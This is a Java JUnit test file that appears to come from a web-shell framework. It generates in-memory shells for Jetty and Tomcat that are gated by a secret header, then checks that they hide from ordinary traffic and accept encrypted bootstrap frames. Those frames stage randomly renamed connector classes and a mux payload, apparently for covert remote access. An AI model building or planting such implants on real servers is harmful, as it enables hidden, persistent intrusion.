package com.noone.javagen.adapter;

import com.noone.javagen.Main;
import com.noone.javagen.Nnep2TestVectors;
import com.noone.javagen.NoOneConnectorToolConfig;
import com.reajason.javaweb.memshell.MemShellResult;
import com.reajason.javaweb.memshell.ShellType;
import com.reajason.javaweb.memshell.config.InjectorConfig;
import com.reajason.javaweb.memshell.config.ShellConfig;
import org.apache.tomcat.util.descriptor.web.FilterDef;
import org.apache.tomcat.util.descriptor.web.FilterMap;
import org.eclipse.jetty.server.HttpConfiguration;
import org.eclipse.jetty.server.HttpConnectionFactory;
import org.eclipse.jetty.server.Request;
import org.eclipse.jetty.server.Server;
import org.eclipse.jetty.server.ServerConnector;
import org.eclipse.jetty.server.handler.AbstractHandler;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.Timeout;

import javax.servlet.Filter;
import javax.servlet.FilterChain;
import javax.servlet.FilterConfig;
import javax.servlet.ServletException;
import javax.servlet.ServletRequest;
import javax.servlet.ServletResponse;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.security.GeneralSecurityException;
import java.security.MessageDigest;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashSet;
import java.util.Set;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.concurrent.atomic.AtomicInteger;

import static org.junit.jupiter.api.Assertions.assertArrayEquals;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

class NoOneExtendedAdapterRuntimeTest {

    private static final byte[] PSK = new byte[32];
    static {
        for (int i = 0; i < PSK.length; i++) PSK[i] = (byte) (0x60 + i);
    }
    private static final String PSK_HEX = hex(PSK);
    private static final byte[] SITE_BASE_ID = siteBaseId();
    private static final byte[] DOWNSTREAM = "DOWNSTREAM".getBytes(StandardCharsets.UTF_8);

    private AutoCloseable server;
    private String baseURL;

    @AfterEach
    void stopServer() throws Exception {
        if (server != null) server.close();
    }

    @Test
    @Timeout(30)
    void jettyCustomizerControlsRequestBoundary() throws Exception {
        String className = "test.jetty.CustomizerShell";
        MemShellResult result = generate("Jetty", ShellType.CUSTOMIZER, className, "/*", "POST");
        BytesLoader loader = new BytesLoader(getClass().getClassLoader());
        Object shell = loader.defineShell(result.getShellBytes()).getConstructor().newInstance();

        Server jetty = new Server();
        ServerConnector connector = new ServerConnector(jetty);
        HttpConfiguration httpConfig = new HttpConfiguration();
        connector.addConnectionFactory(new HttpConnectionFactory(httpConfig));
        jetty.addConnector(connector);
        AtomicInteger downstreamCalls = new AtomicInteger();
        httpConfig.addCustomizer((HttpConfiguration.Customizer) shell);
        jetty.setHandler(new AbstractHandler() {
            @Override
            public void handle(String target, Request baseRequest, HttpServletRequest request,
                               HttpServletResponse response) throws IOException {
                downstreamCalls.incrementAndGet();
                response.setStatus(200);
                response.setContentType("text/plain");
                response.getOutputStream().write(DOWNSTREAM);
                baseRequest.setHandled(true);
            }
        });
        jetty.start();
        server = jetty::stop;
        baseURL = "http://127.0.0.1:" + connector.getLocalPort();

        Response handled = http("POST", "/", "secret", new byte[]{1, 2, 3});
        assertEquals(400, handled.status);
        assertEquals(0, handled.body.length);
        assertEquals(0, downstreamCalls.get());

        Response passThrough = http("POST", "/", "wrong", new byte[]{1, 2, 3});
        assertEquals(200, passThrough.status);
        assertArrayEquals(DOWNSTREAM, passThrough.body);
        assertEquals(1, downstreamCalls.get());
    }

    @Test
    @Timeout(30)
    void tomcatAgentAdapterHandlesRequestsFromInjectedFilter() throws Exception {
        String className = "test.tomcat.AgentShell";
        MemShellResult result = generate("Tomcat", ShellType.AGENT_FILTER_CHAIN, className, "/*", "POST");
        BytesLoader loader = new BytesLoader(getClass().getClassLoader());
        Object shell = loader.defineShell(result.getShellBytes()).getConstructor().newInstance();
        AtomicInteger downstreamCalls = new AtomicInteger();

        org.apache.catalina.startup.Tomcat tomcat = new org.apache.catalina.startup.Tomcat();
        tomcat.setPort(0);
        org.apache.catalina.Context context = tomcat.addContext("", null);
        context.setParentClassLoader(loader);
        org.apache.catalina.startup.Tomcat.addServlet(context, "downstream",
                new DownstreamServlet(downstreamCalls));
        context.addServletMappingDecoded("/*", "downstream");
        installFilter(context, "agent", new DelegatingFilter(shell));
        tomcat.start();
        server = () -> { tomcat.stop(); tomcat.destroy(); };
        baseURL = "http://127.0.0.1:" + tomcat.getConnector().getLocalPort();

        Response handled = http("POST", "/", "secret", new byte[]{1, 2, 3});
        assertEquals(400, handled.status);
        assertEquals(0, handled.body.length);
        assertEquals(0, downstreamCalls.get());

        Response passThrough = http("POST", "/", "wrong", new byte[]{1, 2, 3});
        assertEquals(200, passThrough.status);
        assertArrayEquals(DOWNSTREAM, passThrough.body);
        assertEquals(1, downstreamCalls.get());

        byte[] connectorBytes = NoOneConnectorSourceFixture.compileCurrentConnector();
        String connectorClassName = com.noone.javagen.ClassNameRandomizer.sampleConnectorClassName();
        byte[] renamed = com.noone.javagen.ClassNameRandomizer.renameClass(connectorBytes, connectorClassName);
        byte[] compressed = NoOneBootstrapFixture.gzip(renamed);
        Response bootstrap = http("POST", "/", "secret", NoOneBootstrapFixture.stageFrame(
                PSK, SITE_BASE_ID, renamed, connectorClassName, new byte[]{1, 2, 3, 4, 5, 6, 7, 8},
                0, 1, compressed, compressed.length, true));
        assertEquals(200, bootstrap.status);
        assertArrayEquals(new byte[]{'N', 'N', 'B', 'S', 4, 1, 0, 0},
                NoOneBootstrapFixture.decryptResponse(bootstrap.body, PSK, SITE_BASE_ID));
        Object connector = NoOneBootstrapFixture.connector(shell);
        assertNotNull(connector);
        assertEquals(connectorClassName, connector.getClass().getName());
        assertEquals(1, downstreamCalls.get());

        int timestamp = (int) (System.currentTimeMillis() / 1000L);
        Response handshakeResponse = http("POST", "/", "secret",
                Nnep2TestVectors.handshakeRequest(PSK, SITE_BASE_ID, timestamp));
        assertEquals(200, handshakeResponse.status);
        Map<String, Object> handshake = unpackResponse(handshakeResponse.body);
        assertEquals("ok", String.valueOf(handshake.get("status")));
        @SuppressWarnings("unchecked")
        Map<String, Object> capabilities = (Map<String, Object>) handshake.get("capabilities");
        assertEquals("java_servlet", String.valueOf(capabilities.get("host_track")));
        assertEquals(Boolean.FALSE, capabilities.get("websocket_upgrade"));

        Response pingResponse = http("POST", "/", "secret",
                Nnep2TestVectors.pingRequest(PSK, SITE_BASE_ID, timestamp));
        assertEquals(200, pingResponse.status);
        Map<String, Object> ping = unpackResponse(pingResponse.body);
        assertEquals("ok", String.valueOf(ping.get("status")));
        assertEquals("1", String.valueOf(ping.get("pong")));
        assertEquals(1, downstreamCalls.get());

        Object stagedConnector = NoOneStreamBridgeFixture.stage(shell, shell.getClass(),
                NoOneStreamBridgeFixture.SERVLET, PSK, SITE_BASE_ID);
        assertNotNull(stagedConnector);
        assertNotNull(NoOneStreamBridgeFixture.bridgeInstance(shell.getClass(), shell));
    }

    @Test
    @Timeout(30)
    void rawWebSocketAdapterServesNnepFrame() throws Exception {
        String className = "test.tomcat.RawWsShell";
        MemShellResult result = generate("Tomcat", ShellType.RAW_WEBSOCKET, className, "/ws", "GET");
        assertNotNull(result.getHelperBytes());
        BytesLoader loader = new BytesLoader(getClass().getClassLoader());
        loader.register(result.getHelperClassName(), result.getHelperBytes());
        Object shell = loader.defineShell(result.getShellBytes()).getConstructor().newInstance();
        Class<?> shellType = shell.getClass();

        org.apache.catalina.startup.Tomcat tomcat = new org.apache.catalina.startup.Tomcat();
        tomcat.setPort(0);
        org.apache.catalina.Context context = tomcat.addContext("", null);
        context.setParentClassLoader(loader);
        AtomicInteger downstreamCalls = new AtomicInteger();
        org.apache.catalina.startup.Tomcat.addServlet(context, "downstream",
                new DownstreamServlet(downstreamCalls));
        context.addServletMappingDecoded("/*", "downstream");
        installFilter(context, "rawws", (Filter) shell);
        tomcat.start();
        server = () -> { tomcat.stop(); tomcat.destroy(); };
        baseURL = "http://127.0.0.1:" + tomcat.getConnector().getLocalPort();
        int port = tomcat.getConnector().getLocalPort();
        int timestamp = (int) (System.currentTimeMillis() / 1000L);
        Set<String> usedUpgradeHeaders = new HashSet<>();

        byte[] connectorBytes = NoOneConnectorSourceFixture.compileCurrentConnector();
        String connectorClassName = com.noone.javagen.ClassNameRandomizer.sampleConnectorClassName();
        byte[] renamed = com.noone.javagen.ClassNameRandomizer.renameClass(connectorBytes, connectorClassName);
        byte[] compressedConnector = NoOneBootstrapFixture.gzip(renamed);

        Response rejectedHttpPost = http("POST", "/ws", "secret", NoOneBootstrapFixture.stageFrame(
                PSK, SITE_BASE_ID, renamed, connectorClassName, new byte[]{1, 2, 3, 4, 5, 6, 7, 8},
                0, 1, compressedConnector, compressedConnector.length, true));
        assertEquals(200, rejectedHttpPost.status);
        assertArrayEquals(DOWNSTREAM, rejectedHttpPost.body);
        assertEquals(1, downstreamCalls.get());
        assertNull(NoOneBootstrapFixture.connector(shell));

        try (Socket rejected = new Socket()) {
            rejected.connect(new InetSocketAddress("127.0.0.1", port), 3000);
            rejected.setSoTimeout(5000);
            OutputStream out = rejected.getOutputStream();
            out.write(webSocketHandshake(port, null).getBytes(StandardCharsets.ISO_8859_1));
            out.flush();
            String response = readHeaders(rejected.getInputStream());
            assertTrue(response.startsWith("HTTP/1.1 200"), response);
            assertArrayEquals(DOWNSTREAM, readHttpBody(rejected.getInputStream(), response));
        }

        try (Socket bootstrapSocket = new Socket()) {
            bootstrapSocket.connect(new InetSocketAddress("127.0.0.1", port), 3000);
            bootstrapSocket.setSoTimeout(5000);
            String upgrade = Base64.getUrlEncoder().withoutPadding().encodeToString(
                    Nnep2TestVectors.handshakeRequest(PSK, SITE_BASE_ID, timestamp));
            assertTrue(usedUpgradeHeaders.add(upgrade));
            OutputStream out = bootstrapSocket.getOutputStream();
            out.write(webSocketHandshake(port, upgrade).getBytes(StandardCharsets.ISO_8859_1));
            out.flush();
            String responseHeaders = readHeaders(bootstrapSocket.getInputStream());
            assertTrue(responseHeaders.startsWith("HTTP/1.1 101"), responseHeaders);

            sendClientFrame(out, 0x2, Nnep2TestVectors.handshakeRequest(PSK, SITE_BASE_ID, timestamp));
            Frame challenge = readServerFrame(bootstrapSocket.getInputStream());
            assertEquals(0x2, challenge.opcode);
            byte[] challengePlain = NoOneBootstrapFixture.decryptResponse(challenge.payload, PSK, SITE_BASE_ID);
            assertEquals(24, challengePlain.length);
            assertEquals('N', challengePlain[0]);
            assertEquals('N', challengePlain[1]);
            assertEquals('B', challengePlain[2]);
            assertEquals('S', challengePlain[3]);

            sendClientFrame(out, 0x2, NoOneBootstrapFixture.stageFrame(
                    PSK, SITE_BASE_ID, renamed, connectorClassName, new byte[]{1, 2, 3, 4, 5, 6, 7, 8},
                    0, 1, compressedConnector, compressedConnector.length, true));
            Frame stageAck = readServerFrame(bootstrapSocket.getInputStream());
            assertEquals(0x2, stageAck.opcode);
            assertArrayEquals(new byte[]{'N', 'N', 'B', 'S', 4, 1, 0, 0},
                    NoOneBootstrapFixture.decryptResponse(stageAck.payload, PSK, SITE_BASE_ID));
            assertNotNull(NoOneBootstrapFixture.connector(shell));

            sendClientFrame(out, 0x2, Nnep2TestVectors.handshakeRequest(PSK, SITE_BASE_ID, timestamp));
            Frame postBootstrapHs = readServerFrame(bootstrapSocket.getInputStream());
            assertEquals(0x2, postBootstrapHs.opcode);
            Map<String, Object> hsPayload = unpackResponse(postBootstrapHs.payload);
            assertEquals("ok", String.valueOf(hsPayload.get("status")));
            @SuppressWarnings("unchecked")
            Map<String, Object> caps = (Map<String, Object>) hsPayload.get("capabilities");
            assertEquals("java_raw_ws", String.valueOf(caps.get("host_track")));
            assertEquals(Boolean.FALSE, caps.get("stream_staged"));

            byte[] muxBytes = NoOneStreamBridgeFixture.muxEngine();
            Map<String, Object> stageReq = new LinkedHashMap<>();
            stageReq.put("op", "transport_stage");
            stageReq.put("mux_payload", muxBytes);
            stageReq.put("mux_sha256", java.security.MessageDigest.getInstance("SHA-256").digest(muxBytes));
            sendClientFrame(out, 0x2, Nnep2TestVectors.unaryRequest(PSK, SITE_BASE_ID, timestamp, stageReq));
            Frame muxStageResp = readServerFrame(bootstrapSocket.getInputStream());
            assertEquals(0x2, muxStageResp.opcode);
            Map<String, Object> muxStagePayload = unpackResponse(muxStageResp.payload);
            assertEquals("ok", String.valueOf(muxStagePayload.get("status")));
            assertEquals(Boolean.TRUE, muxStagePayload.get("stream_staged"));

            sendClientFrame(out, 0x8, new byte[0]);
        }

        try (Socket socket = new Socket()) {
            socket.connect(new InetSocketAddress("127.0.0.1", port), 3000);
            socket.setSoTimeout(5000);
            String upgrade = Base64.getUrlEncoder().withoutPadding().encodeToString(
                    Nnep2TestVectors.handshakeRequest(PSK, SITE_BASE_ID, timestamp));
            assertTrue(usedUpgradeHeaders.add(upgrade));
            String handshake = webSocketHandshake(port, upgrade);
            OutputStream out = socket.getOutputStream();
            out.write(handshake.getBytes(StandardCharsets.ISO_8859_1));
            out.flush();
            String responseHeaders = readHeaders(socket.getInputStream());
            assertTrue(responseHeaders.startsWith("HTTP/1.1 101"), responseHeaders);

            byte[] clientSalt = Nnep2TestVectors.randomBytes(16);
            sendClientFrame(out, 0x2, Nnep2TestVectors.sessionOpenRequest(PSK, SITE_BASE_ID, timestamp, clientSalt));
            Frame handshakeFrame = readServerFrame(socket.getInputStream());
            assertEquals(0x2, handshakeFrame.opcode);
            Nnep2TestVectors.SessionState sess = Nnep2TestVectors.SessionState.fromHandshakeResponse(
                    PSK, SITE_BASE_ID, clientSalt, handshakeFrame.payload);

            byte[] pingNtlv = Nnep2TestVectors.encodeNtlv(java.util.Collections.singletonMap("op", "ping"));
            byte[] req0 = new byte[4 + pingNtlv.length];
            req0[3] = 7;
            System.arraycopy(pingNtlv, 0, req0, 4, pingNtlv.length);
            sendClientFrame(out, 0x2, sess.packC2E(0, 0, 0, req0));
            Frame pong = readServerFrame(socket.getInputStream());
            assertEquals(0x2, pong.opcode);
            Nnep2TestVectors.StatefulFrame pongFrame = sess.unpackE2C(pong.payload);
            assertEquals(0, pongFrame.mode);
            assertEquals(0, pongFrame.streamId);
            assertEquals(7, pongFrame.payload[3] & 255);
            @SuppressWarnings("unchecked")
            Map<String, Object> payload = (Map<String, Object>) Nnep2TestVectors.decodeNtlv(
                    Arrays.copyOfRange(pongFrame.payload, 4, pongFrame.payload.length));
            assertEquals("ok", String.valueOf(payload.get("status")));
            assertEquals("1", String.valueOf(payload.get("pong")));

            sendClientFrame(out, 0x8, new byte[0]);
        }
    }

    private static String webSocketHandshake(int port, String upgrade) {
        return "GET /ws HTTP/1.1\r\n"
                + "Host: 127.0.0.1:" + port + "\r\n"
                + "Upgrade: websocket\r\n"
                + "Connection: Upgrade\r\n"
                + "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
                + "Sec-WebSocket-Version: 13\r\n"
                + "X-Gate: secret\r\n"
                + (upgrade == null ? "" : "X-NNEP-Upgrade: " + upgrade + "\r\n")
                + "\r\n";
    }

    private static byte[] readHttpBody(InputStream in, String headers) throws IOException {
        int length = 0;
        for (String line : headers.split("\\r\\n")) {
            if (line.toLowerCase(java.util.Locale.ROOT).startsWith("content-length:")) {
                length = Integer.parseInt(line.substring(line.indexOf(':') + 1).trim());
            }
        }
        byte[] body = new byte[length];
        new DataInputStream(in).readFully(body);
        return body;
    }

    private static void installFilter(org.apache.catalina.Context context, String name, Filter filter) {
        FilterDef definition = new FilterDef();
        definition.setFilterName(name);
        definition.setFilter(filter);
        context.addFilterDef(definition);
        FilterMap mapping = new FilterMap();
        mapping.setFilterName(name);
        mapping.addURLPattern("/*");
        context.addFilterMap(mapping);
    }

    private static MemShellResult generate(String server, String shellType, String className,
                                           String urlPattern, String requestMethod) throws Exception {
        ShellConfig config = ShellConfig.builder().server(server).shellTool("NoOne")
                .shellType(shellType).targetJreVersion(52).jakarta(false).shrink(true).build();
        InjectorConfig injector = InjectorConfig.builder().shellClassName(className)
                .injectorClassName(className + "Injector").urlPattern(urlPattern).build();
        NoOneConnectorToolConfig tool = new NoOneConnectorToolConfig();
        tool.setShellClassName(className);
        tool.setPskHex(PSK_HEX);
        tool.setSiteBaseIdHex(hex(SITE_BASE_ID));
        tool.setTrafficMode("header");
        tool.setTrafficName("X-Gate");
        tool.setTrafficValue("secret");
        tool.setRequestMethod(requestMethod);
        return Main.generateConnector(config, injector, tool);
    }

    private Response http(String method, String path, String gate, byte[] body) throws IOException {
        HttpURLConnection connection = (HttpURLConnection) new URL(baseURL + path).openConnection();
        connection.setConnectTimeout(3000);
        connection.setReadTimeout(5000);
        connection.setRequestMethod(method);
        if (gate != null) connection.setRequestProperty("X-Gate", gate);
        if (body != null) {
            connection.setDoOutput(true);
            connection.setFixedLengthStreamingMode(body.length);
            connection.getOutputStream().write(body);
        }
        int status = connection.getResponseCode();
        InputStream in = status >= 400 ? connection.getErrorStream() : connection.getInputStream();
        byte[] responseBody = in == null ? new byte[0] : in.readAllBytes();
        connection.disconnect();
        return new Response(status, responseBody);
    }

    private static void sendClientFrame(OutputStream out, int opcode, byte[] payload) throws IOException {
        out.write(0x80 | opcode);
        int mask = 0x1a2b3c4d;
        if (payload.length < 126) {
            out.write(0x80 | payload.length);
        } else if (payload.length <= 65535) {
            out.write(0x80 | 126);
            out.write(payload.length >>> 8);
            out.write(payload.length);
        } else {
            out.write(0x80 | 127);
            long len = payload.length;
            for (int shift = 56; shift >= 0; shift -= 8) {
                out.write((int) (len >>> shift));
            }
        }
        out.write(mask >>> 24);
        out.write(mask >>> 16);
        out.write(mask >>> 8);
        out.write(mask);
        for (int i = 0; i < payload.length; i++) {
            out.write(payload[i] ^ (mask >>> (24 - (i % 4) * 8)));
        }
        out.flush();
    }

    private static Frame readServerFrame(InputStream in) throws IOException {
        int first = readByte(in);
        int second = readByte(in);
        int opcode = first & 0x0f;
        long length = second & 0x7f;
        if (length == 126) {
            length = (readByte(in) << 8) | readByte(in);
        } else if (length == 127) {
            length = 0;
            for (int i = 0; i < 8; i++) length = (length << 8) | readByte(in);
        }
        assertTrue(length >= 0 && length <= 5 * 1024 * 1024);
        byte[] payload = new byte[(int) length];
        new DataInputStream(in).readFully(payload);
        return new Frame(opcode, payload);
    }

    private static int readByte(InputStream in) throws IOException {
        int value = in.read();
        if (value < 0) throw new IOException("unexpected end of stream");
        return value;
    }

    private static String readHeaders(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        int matched = 0;
        while (matched < 4) {
            int value = in.read();
            if (value < 0) throw new IOException("unexpected end of stream");
            out.write(value);
            if (matched == 0 && value == '\r') matched = 1;
            else if (matched == 1 && value == '\n') matched = 2;
            else if (matched == 2 && value == '\r') matched = 3;
            else if (matched == 3 && value == '\n') matched = 4;
            else matched = value == '\r' ? 1 : 0;
        }
        return new String(out.toByteArray(), StandardCharsets.ISO_8859_1);
    }

    private static byte[] siteBaseId() {
        try {
            return Nnep2TestVectors.defaultSiteBaseId(PSK);
        } catch (GeneralSecurityException e) {
            throw new ExceptionInInitializerError(e);
        }
    }

    private static byte[] packFrame(int timestamp) throws Exception {
        return Nnep2TestVectors.pingRequest(PSK, SITE_BASE_ID, timestamp);
    }

    private static Map<String, Object> unpackResponse(byte[] wire) throws Exception {
        return Nnep2TestVectors.unpackResponse(wire, PSK, SITE_BASE_ID);
    }

    private static String hex(byte[] bytes) {
        StringBuilder out = new StringBuilder(bytes.length * 2);
        for (byte value : bytes) {
            out.append(Character.forDigit((value >>> 4) & 0xf, 16));
            out.append(Character.forDigit(value & 0xf, 16));
        }
        return out.toString();
    }

    private static final class DelegatingFilter implements Filter {
        private final Object shell;

        DelegatingFilter(Object shell) {
            this.shell = shell;
        }

        @Override
        public void init(FilterConfig filterConfig) {
        }

        @Override
        public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain)
                throws IOException, ServletException {
            try {
                if (shell.equals(new Object[]{request, response})) return;
            } catch (Throwable ignored) {
            }
            chain.doFilter(request, response);
        }

        @Override
        public void destroy() {
        }
    }

    public static final class DownstreamServlet extends HttpServlet {
        private final AtomicInteger calls;

        public DownstreamServlet() {
            this(new AtomicInteger());
        }

        DownstreamServlet(AtomicInteger calls) {
            this.calls = calls;
        }

        @Override
        protected void service(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            calls.incrementAndGet();
            resp.getOutputStream().write(DOWNSTREAM);
        }
    }

    private static final class BytesLoader extends ClassLoader {
        private final Map<String, byte[]> classes = new LinkedHashMap<>();

        BytesLoader(ClassLoader parent) {
            super(parent);
        }

        void register(String name, byte[] bytes) {
            classes.put(name, bytes);
        }

        Class<?> defineShell(byte[] bytes) throws ClassNotFoundException {
            String name = className(bytes);
            register(name, bytes);
            return defineClass(name, bytes, 0, bytes.length);
        }

        @Override
        protected Class<?> findClass(String name) throws ClassNotFoundException {
            byte[] bytes = classes.get(name);
            if (bytes == null) return super.findClass(name);
            return defineClass(name, bytes, 0, bytes.length);
        }

        private static String className(byte[] bytes) throws ClassNotFoundException {
            try {
                DataInputStream in = new DataInputStream(new java.io.ByteArrayInputStream(bytes));
                if (in.readInt() != 0xcafebabe) throw new ClassNotFoundException("invalid class file");
                in.readUnsignedShort();
                in.readUnsignedShort();
                int count = in.readUnsignedShort();
                String[] names = new String[count];
                int[] classes = new int[count];
                for (int i = 1; i < count; i++) {
                    int tag = in.readUnsignedByte();
                    switch (tag) {
                        case 1 -> names[i] = in.readUTF();
                        case 3, 4 -> in.skipBytes(4);
                        case 5, 6 -> {
                            in.skipBytes(8);
                            i++;
                        }
                        case 7, 8, 16, 19, 20 -> {
                            int value = in.readUnsignedShort();
                            if (tag == 7) classes[i] = value;
                        }
                        case 9, 10, 11, 12, 17, 18 -> in.skipBytes(4);
                        case 15 -> in.skipBytes(3);
                        default -> throw new ClassNotFoundException("unsupported class constant");
                    }
                }
                in.skipBytes(2);
                int thisClass = in.readUnsignedShort();
                in.skipBytes(2);
                return names[classes[thisClass]].replace('/', '.');
            } catch (IOException | RuntimeException e) {
                throw new ClassNotFoundException("cannot read generated class name", e);
            }
        }
    }

    private static final class Frame {
        final int opcode;
        final byte[] payload;

        Frame(int opcode, byte[] payload) {
            this.opcode = opcode;
            this.payload = payload;
        }
    }

    private static final class Response {
        final int status;
        final byte[] body;

        Response(int status, byte[] body) {
            this.status = status;
            this.body = body;
        }
    }
}
